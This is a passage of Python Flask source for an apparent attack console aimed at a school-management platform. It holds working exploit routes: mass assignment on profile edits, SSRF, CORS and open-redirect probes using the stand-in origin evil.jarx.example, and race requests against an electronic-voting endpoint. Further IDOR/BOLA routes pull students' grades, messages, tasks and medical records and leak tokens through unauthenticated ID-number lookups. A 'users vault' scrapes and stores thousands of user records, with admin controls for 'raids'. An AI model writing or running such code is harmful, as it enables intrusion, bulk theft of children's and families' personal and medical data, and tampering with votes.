def api_mass_assign():
    err = check_locked("mass_assign")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "541").strip()
    extra = b.get("fields") or {}
    sess = get_session(sid_from_request())
    r_before = proxy("GET", f"{TARGET}/public/cambiadatos/{uid}/edit", sess=sess,
                     headers=BROWSER_HEADERS)
    if not r_before.get("ok"):
        return jsonify(ok=False, error=r_before.get("error", "fetch failed")), 502
    soup = BeautifulSoup(r_before["text"], "html.parser")
    form = soup.find("form")
    action = form.get("action") if form else f"/public/cambiadatos/{uid}"
    fields = {}
    for inp in soup.find_all("input", {"name": True}):
        fields[inp["name"]] = inp.get("value", "")
    baseline = dict(fields)
    for k, v in extra.items():
        fields[k] = str(v)
    r_post = proxy("POST", f"{TARGET}{action}", sess=sess,
                   headers={**BROWSER_HEADERS, "Content-Type": "application/x-www-form-urlencoded"},
                   data=fields)
    r_after = proxy("GET", f"{TARGET}/public/buscarusuario/{uid}", sess=sess,
                    headers=BROWSER_HEADERS)
    after_fields = parse_user_fields(r_after.get("text", "")) if r_after.get("ok") else {}
    accepted = {k: after_fields.get(k) for k in extra if after_fields.get(k) == str(extra[k])}
    return jsonify(ok=True, status=r_post.get("status", 0), id=uid,
                   accepted=accepted,
                   rejected=[k for k in extra if k not in accepted],
                   after_snapshot={k: after_fields.get(k) for k in
                                   ("id_tipo_usuario", "idperfil", "cedulausu", "emailusu")})


@app.route("/api/probe/ssrf", methods=["POST"])
def api_probe_ssrf():
    err = check_locked("ssrf")
    if err:
        return err
    b = request.get_json(force=True)
    url = (b.get("url") or "").strip()
    if not url or not safe_url_guard(url):
        return jsonify(ok=False, error="URL no permitida"), 400
    sess = get_session(sid_from_request())
    r = proxy("GET", url, sess=sess, headers=BROWSER_HEADERS, timeout=8)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], raw_len=r["raw_len"],
                   server=r.get("server", ""), text=r["text"][:3000])


@app.route("/api/probe/cors", methods=["POST"])
def api_probe_cors():
    err = check_locked("cors")
    if err:
        return err
    sess = get_session(sid_from_request())
    endpoints = ["/public/votoelectronico/261", "/public/buscarusuario/1",
                 "/public/comunicacionesenviarbandejarepresentante",
                 "/runapimovil/public/tiemporestanteleccion/1"]
    results = []
    for ep in endpoints:
        url = MOBILE + ep.replace("/runapimovil/public", "") if "/runapimovil" in ep else TARGET + ep
        r = proxy("GET", url, sess=sess,
                  headers={**BROWSER_HEADERS, "Origin": "https://evil.jarx.example"})
        if not r.get("ok"):
            results.append({"url": url, "error": r.get("error")})
            continue
        acao = r.get("headers", {}).get("Access-Control-Allow-Origin", "")
        acac = r.get("headers", {}).get("Access-Control-Allow-Credentials", "")
        results.append({"url": url, "status": r["status"], "acao": acao,
                        "acac": acac,
                        "vulnerable": bool(acao and acao in ("*", "https://evil.jarx.example"))})
    return jsonify(ok=True, results=results)


@app.route("/api/probe/redirect", methods=["POST"])
def api_probe_redirect():
    err = check_locked("redirect")
    if err:
        return err
    b = request.get_json(force=True)
    path = b.get("path") or "/public/redirect"
    param = b.get("param") or "next"
    target = b.get("target") or "https://evil.jarx.example/pwn"
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}{path}", sess=sess,
              headers=BROWSER_HEADERS, params={param: target})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    loc = r.get("headers", {}).get("Location", "")
    return jsonify(ok=True, status=r["status"], location=loc,
                   open_redirect=bool(loc and target in loc))


@app.route("/api/probe/racer", methods=["POST"])
def api_probe_racer():
    err = check_locked("racer")
    if err:
        return err
    b = request.get_json(force=True)
    path = b.get("path") or "/public/votoelectronico/261/vote"
    method = (b.get("method") or "POST").upper()
    data = b.get("data") or {}
    count = min(int(b.get("count") or 10), 30)

    def one(_):
        s = get_session(sid_from_request())
        return proxy(method, f"{TARGET}{path}", sess=s, headers=BROWSER_HEADERS,
                     data=data if method != "GET" else None,
                     params=data if method == "GET" else None)

    with ThreadPoolExecutor(max_workers=count) as pool:
        results = list(pool.map(one, range(count)))
    statuses = [r.get("status", 0) for r in results]
    ok_count = sum(1 for s in statuses if 200 <= s < 300)
    return jsonify(ok=True, count=count,
                   statuses=statuses,
                   ok_count=ok_count,
                   race_success=ok_count > 1)


# ---------------------------------------------------------------- Users vault
@app.route("/api/users", methods=["GET"])
def api_users_list():
    if not is_admin():
        return jsonify(ok=False, error="Solo administrador", denied=True), 403
    q = request.args.get("q", "")
    try:
        limit = max(1, min(int(request.args.get("limit", 500)), 2000))
    except ValueError:
        limit = 500
    try:
        return jsonify(ok=True, total=jarx_db.users_count(),
                       users=jarx_db.list_users(q, limit))
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/users/<int:uid>", methods=["GET"])
def api_users_profile(uid: int):
    if not is_admin():
        return jsonify(ok=False, error="Solo administrador", denied=True), 403
    try:
        rec = jarx_db.get_user(uid)
        if not rec:
            return jsonify(ok=False, error="Usuario no escaneado"), 404
        return jsonify(ok=True, **rec)
    except Exception as e:
        return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/users/scan", methods=["POST"])
def api_users_scan():
    """Scan /public/buscarusuario/{id} for one ID or a range and store every field."""
    if not is_admin() and not is_ranger():
        return jsonify(ok=False, error="Escaneo requiere rol ranger/coadmin/admin", denied=True), 403
    b = request.get_json(force=True)
    start = b.get("start", b.get("id"))
    end = b.get("end", start)
    try:
        start, end = int(start), int(end)
    except (TypeError, ValueError):
        return jsonify(ok=False, error="ID inválido"), 400
    if start < 1 or end < start or end - start > 2000:
        return jsonify(ok=False, error="Rango inválido (máx 2000 IDs)"), 400
    sess = get_session(sid_from_request())
    base = _current_target()
    saved, failed, samples = 0, 0, []
    for uid in range(start, end + 1):
        r = proxy("GET", f"{base}/public/buscarusuario/{uid}", sess=sess,
                  headers={"User-Agent": UA, "Accept": "application/json"})
        rec = _json_or_text(r.get("text", "")) if r.get("ok") else None
        if isinstance(rec, dict) and rec.get("id") is not None:
            try:
                jarx_db.save_user(int(rec["id"]), rec)
                jarx_db.save_ue_student(base, int(rec["id"]), rec)
                saved += 1
                if len(samples) < 5:
                    samples.append({"id": rec["id"], "login": rec.get("login"),
                                    "fields": len(rec), "has_token": bool(rec.get("token"))})
                continue
            except Exception:
                pass
        failed += 1
    audit("users_scan", f"{start}-{end} saved={saved} failed={failed}", "info")
    return jsonify(ok=True, range=[start, end], saved=saved, failed=failed,
                   total=jarx_db.users_count(), samples=samples)


# ---------------------------------------------------------------- 2026-12-29 findings (§3.14-§3.23)
def _anon_session() -> requests.Session:
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept": "application/json",
                      "X-Requested-With": "XMLHttpRequest", "Accept-Encoding": "identity"})
    s.verify = False
    return s


def _json_or_text(text: str):
    try:
        return json.loads(text)
    except Exception:
        return None


@app.route("/api/v2/cedula/anon", methods=["POST"])
def api_v2_cedula_anon():
    """§3.14/§3.15/§3.16/§3.19 — unauthenticated cédula lookups (anon token leak)."""
    err = check_locked("idor")
    if err: return err
    b = request.get_json(force=True)
    ced = str(b.get("cedula") or "").strip()
    mode = b.get("mode", "user")
    paths = {
        "user":     f"/public/buscar-representante-web/{urllib.parse.quote(ced)}",
        "student":  f"/public/buscar-estudiante-web/{urllib.parse.quote(ced)}",
        "billing":  f"/public/buscar_documento_usuariocliente_formulario?valor={urllib.parse.quote(ced)}&tipo_identificacion=1",
        "auth":     f"/public/buscar_representante/{urllib.parse.quote(ced)}",
        "student_auth": f"/public/buscar_estudiante/{urllib.parse.quote(ced)}",
    }
    if mode not in paths:
        return jsonify(ok=False, error="modo inválido"), 400
    sess = _anon_session() if not mode.endswith("_auth") else get_session(sid_from_request())
    r = proxy("GET", target_url(paths[mode]), sess=sess, headers={"User-Agent": UA})
    parsed = _json_or_text(r.get("text", ""))
    out = {"ok": r.get("ok", False), "status": r.get("status"),
           "raw_len": r.get("raw_len"), "mode": mode, "cedula_len": len(ced)}
    if isinstance(parsed, dict):
        rec = parsed.get("data") if isinstance(parsed.get("data"), dict) else parsed
        out["fields"] = len(rec)
        out["id"] = rec.get("id")
        out["id_tipo_usuario"] = rec.get("id_tipo_usuario")
        out["login"] = rec.get("login")
        out["token_len"] = len(str(rec.get("token") or ""))
        out["has_token"] = bool(rec.get("token"))
        out["token"] = rec.get("token") if b.get("show_token") else None
        out["sample_keys"] = list(rec.keys())[:20]
        out["status_flag"] = parsed.get("status")
        out["message"] = parsed.get("message")
    elif isinstance(parsed, list):
        out["elements"] = len(parsed)
        rec = parsed[1] if len(parsed) > 1 and isinstance(parsed[1], dict) else {}
        out["fields"] = len(rec)
        out["path"] = rec.get("path")
    return jsonify(out)


def target_url(path: str) -> str:
    if path.startswith("http"):
        return path
    return TARGET + (path if path.startswith("/") else "/" + path)


@app.route("/api/v2/mobile/detail-bola", methods=["POST"])
def api_v2_mobile_detail_bola():
    """§3.17 — mobile single-communication BOLA ignoring idestudiante."""
    err = check_locked("mobile_bola")
    if err: return err
    b = request.get_json(force=True)
    token = b.get("token") or ""
    cab = str(b.get("idcabecera") or "")
    sid = str(b.get("student_a") or "261")
    r = proxy("GET", f"{MOBILE}/comunicacionesleerrepresentantemovil",
              sess=_anon_session(), params={"idcabecera": cab, "idanolectivo": "40",
                                            "idestudiante": sid, "newapp": "2", "token": token})
    parsed = _json_or_text(r.get("text", "")) or {}
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   parse_error=bool(r.get("debug")),
                   code=parsed.get("code") if isinstance(parsed, dict) else None,
                   has_detail=bool(parsed.get("detallecomunicacion") if isinstance(parsed, dict) else False))


@app.route("/api/v2/web/message-bola", methods=["POST"])
def api_v2_web_message_bola():
    """§3.18 — web single-communication BOLA by idcabecera."""
    err = check_locked("comms")
    if err: return err
    b = request.get_json(force=True)
    cab = str(b.get("idcabecera") or "")
    sid = str(b.get("idestudiante") or "261")
    r = proxy("GET", f"{TARGET}/public/comunicacionesleerrepresentante",
              sess=get_session(sid_from_request()),
              params={"idcabecera": cab, "tipousuario": "0", "estado": "0",
                      "tipo": "0", "materia": "0", "nombrebusqueda": "Enviadas",
                      "desdecomunicacion": "0", "curso": "0",
                      "idestudiante": sid, "idprofesor": "0"})
    text = r.get("text", "")
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   has_subject=("Asunto" in text), echoes_id=(cab in text),
                   preview=text[:400] if b.get("preview") else "")


@app.route("/api/v2/mobile/tasks-bola", methods=["POST"])
def api_v2_mobile_tasks_bola():
    """§3.20 — vertarearepresentantemovil tipo=2/3 BOLA."""
    err = check_locked("mobile_bola")
    if err: return err
    b = request.get_json(force=True)
    token, sid = b.get("token") or "", str(b.get("student_a") or "261")
    tipo = str(b.get("tipo") or "2")
    r = proxy("GET", f"{MOBILE}/vertarearepresentantemovil",
              sess=_anon_session(),
              params={"tipo": tipo, "idanolectivo": "40", "idestudiante": sid,
                      "top": "0", "newapp": "2", "token": token})
    parsed = _json_or_text(r.get("text", "")) or {}
    datos = parsed.get("datos") if isinstance(parsed, dict) else None
    ids = set()
    if isinstance(datos, list):
        for row in datos:
            if isinstance(row, dict):
                for k in ("id", "idtareaencabezado"):
                    if row.get(k) is not None:
                        ids.add(str(row[k]))
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   code=parsed.get("code") if isinstance(parsed, dict) else None,
                   rows=len(datos) if isinstance(datos, list) else 0,
                   unique_ids=len(ids))


@app.route("/api/v2/mobile/grades-bola", methods=["POST"])
def api_v2_mobile_grades_bola():
    """§3.21 — three mobile grade BOLA endpoints."""
    err = check_locked("mobile_bola")
    if err: return err
    b = request.get_json(force=True)
    token = b.get("token") or ""
    sid = str(b.get("student_a") or "261")
    course = str(b.get("idcurso") or "272")
    subject = str(b.get("idcursomateria") or "759")
    partial = str(b.get("id") or "500")
    ep = b.get("endpoint", "parciales_total")
    table = {
        "parciales_total": ("vernotasparcialesrepresentantetotalmovil",
                            {"id": partial, "idestudiante": sid, "idcurso": course,
                             "idanolectivo": "40", "newapp": "2", "token": token}),
        "quimestrales_total": ("vernotasquimestralesrepresentantetotalmovil",
                               {"id": partial, "idestudiante": sid, "idcurso": course,
                                "idanolectivo": "40", "newapp": "2", "token": token}),
        "parciales_detalle": ("vernotasparcialesdetallemovil",
                              {"id": partial, "idcursomateria": subject,
                               "idestudiante": sid, "idcurso": course,
                               "idanolectivo": "40", "newapp": "2", "token": token}),
    }
    if ep not in table:
        return jsonify(ok=False, error="endpoint inválido"), 400
    name, params = table[ep]
    r = proxy("GET", f"{MOBILE}/{name}", sess=_anon_session(), params=params)
    parsed = _json_or_text(r.get("text", "")) or {}
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   code=parsed.get("code") if isinstance(parsed, dict) else None,
                   keys=list(parsed.keys())[:12] if isinstance(parsed, dict) else [],
                   endpoint=name)


@app.route("/api/v2/medical/idor", methods=["POST"])
def api_v2_medical_idor():
    """§3.22 — GET /public/medico/{id} medical/identity record IDOR."""
    err = check_locked("dece")
    if err: return err
    uid = str((request.get_json(force=True)).get("id") or "245")
    r = proxy("GET", f"{TARGET}/public/medico/{urllib.parse.quote(uid)}",
              sess=get_session(sid_from_request()), headers=BROWSER_HEADERS)
    text = r.get("text", "")
    soup = BeautifulSoup(text, "html.parser")
    hidden = {i.get("name"): i.get("value") for i in soup.find_all("input", {"name": True})
              if i.get("name") in ("id0", "iddece")}
    form = soup.find("form")
    return jsonify(ok=True, status=r.get("status"), len=r.get("raw_len"),
                   medical_view=("Ficha médica" in text),
                   has_conadis=("Conadis" in text or "CONADIS" in text),
                   hidden=hidden, form_action=form.get("action") if form else "")


@app.route("/api/v2/teacher/supervision", methods=["POST"])
def api_v2_teacher_supervision():
    """§3.23 — teacher-role mobile supervision BOLA."""
    err = check_locked("mobile_bola")
    if err: return err
    b = request.get_json(force=True)
    token = b.get("token") or ""
    ep = b.get("endpoint", "supervision-destinatarios")
    allowed = ("supervision-cursos", "supervision-destinatarios", "supervision-estudiante",
               "supervision-tareas", "supervision-tareas-detalle",
               "supervision-comunicaciones", "supervision-comunicacion-leer")
    if ep not in allowed:
        return jsonify(ok=False, error="endpoint inválido"), 400
    params = {"idanolectivo": "40", "newapp": "2", "token": token}
    for k in ("curso", "id", "idestudiante", "tipo", "idcabecera"):
        if b.get(k) is not None:
            params[k] = str(b[k])
    r = proxy("GET", f"{MOBILE}/{ep}", sess=_anon_session(), params=params)
    parsed = _json_or_text(r.get("text", "")) or {}
    out = {"ok": True, "endpoint": ep, "status": r.get("status"),
           "len": r.get("raw_len"),
           "code": parsed.get("code") if isinstance(parsed, dict) else None}
    if isinstance(parsed, dict):
        for k in ("datos", "datoscomunicacion", "detallecomunicacion", "estudiante",
                  "representante", "tareasenviadas"):
            v = parsed.get(k)
            if isinstance(v, list):
                out[k + "_rows"] = len(v)
            elif isinstance(v, dict):
                out[k + "_fields"] = len(v)
    return jsonify(out)


# ---------------------------------------------------------------- lockdown
@app.route("/api/lockdown", methods=["GET"])
def api_lockdown_get():
    with _admin_state_lock:
        cfg = dict(ADMIN_SETTINGS)
    return jsonify(
        ok=True,
        sections=locked_sections(),
        is_admin=is_admin(),
        lockable=LOCKABLE,
        allow_rangs_raids=jarx_db.allow_rangs_raids() if _db_ok() else True,
        raid_flags=jarx_db.raid_flags() if _db_ok() else {},
        settings=cfg,
        active_jobs=len([j for j in _enum_jobs.values() if j.running]),
        sessions=len(_sessions),
    )


@app.route("/api/lockdown", methods=["POST"])
def api_lockdown_set():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    b = request.get_json(force=True)
    sections = set(b.get("sections") or []) & set(LOCKABLE)
    with _lockdown_lock:
        _lockdown["sections"] = sections
    audit("lockdown_set", ", ".join(sorted(sections)) or "none", "warn")
    return jsonify(ok=True, sections=sorted(sections))


# ---------------------------------------------------------------- admin
@app.route("/api/admin/requests", methods=["GET"])
def api_admin_requests():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    try:
        reqs = jarx_db.list_access_requests()
        allowed = jarx_db.list_allowed()
        return jsonify(ok=True, requests=reqs, allowed=allowed,
                       allow_rangs_raids=jarx_db.allow_rangs_raids(),
                       raid_flags=jarx_db.raid_flags())
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 500


@app.route("/api/admin/requests/decide", methods=["POST"])
def api_admin_decide():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    b = request.get_json(force=True)
    rid = int(b.get("id") or 0)
    approve = bool(b.get("approve"))
    try:
        jarx_db.decide_access_request(rid, approve, _current_username() or "admin")
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 500
    audit("access_decide", f"id={rid} approve={approve}", "warn")
    return jsonify(ok=True)


@app.route("/api/admin/allowed", methods=["DELETE"])
def api_admin_allowed_delete():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    b = request.get_json(force=True)
    try:
        jarx_db.revoke_access(b.get("username", ""))
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 500
    audit("access_revoke", b.get("username", ""), "warn")
    return jsonify(ok=True)


@app.route("/api/admin/raids", methods=["GET", "POST"])
def api_admin_raids():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    if request.method == "GET":
        return jsonify(ok=True,
                       allow_rangs_raids=jarx_db.allow_rangs_raids(),
                       flags=jarx_db.raid_flags())
    b = request.get_json(force=True)
    try:
        if "allow_rangs_raids" in b:
            jarx_db.set_allow_rangs_raids(bool(b["allow_rangs_raids"]))
        for k, v in b.items():
            if k.startswith("raid_"):
                jarx_db.set_raid_allowed(k, bool(v))
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 500
    audit("raids_update", json.dumps(b)[:300], "warn")
    return jsonify(ok=True,
                   allow_rangs_raids=jarx_db.allow_rangs_raids(),
                   flags=jarx_db.raid_flags())


@app.route("/api/admin/settings", methods=["POST"])
def api_admin_settings():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    b = request.get_json(force=True)
    allowed = ("target", "mobile", "ua", "max_output", "proxy_timeout",
               "kill_switch", "rate_limit_global", "allowed_origins")
    with _admin_state_lock:
        for k in allowed:
            if k in b:
                ADMIN_SETTINGS[k] = b[k]
        ADMIN_SETTINGS["max_output"] = max(10_000, int(ADMIN_SETTINGS["max_output"]))
        ADMIN_SETTINGS["proxy_timeout"] = max(1, float(ADMIN_SETTINGS["proxy_timeout"]))
        ADMIN_SETTINGS["rate_limit_global"] = max(0.0, float(ADMIN_SETTINGS["rate_limit_global"]))
        cfg = dict(ADMIN_SETTINGS)
    audit("settings_update", json.dumps(b)[:400], "warn")
    return jsonify(ok=True, settings=cfg)


@app.route("/api/admin/audit", methods=["GET"])
def api_admin_audit():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    with _audit_lock:
        entries = list(_audit_log)
    db_entries = []
    try:
        db_entries = jarx_db.recent_events(200)
    except Exception:
        pass
    return jsonify(ok=True, entries=entries[-200:], db_entries=db_entries)


@app.route("/api/admin/sessions", methods=["GET"])
def api_admin_sessions():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    sess_list = []
    with _sessions_lock:
        for sid, s in _sessions.items():
            sess_list.append({"sid": sid[:8], "cookies": list(s.cookies.get_dict().keys())})
    jobs = []
    with _enum_jobs_lock:
        for jid, j in _enum_jobs.items():
            jobs.append({"job_id": jid, "running": j.running,
                         "elapsed": int(time.time() - j.started)})
    return jsonify(ok=True, sessions=sess_list, jobs=jobs)


@app.route("/api/admin/killall", methods=["POST"])
def api_admin_killall():
    if not is_admin():
        return jsonify(ok=False, error="admin only"), 403
    with _enum_jobs_lock:
        for j in _enum_jobs.values():
            if j.running:
                j.kill()
    with _sessions_lock:
        _sessions.clear()
    audit("killall", "all jobs and sessions killed", "warn")
    return jsonify(ok=True)


# Render / WSGI: `app` is importable by gunicorn (`gunicorn console:app`).
if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
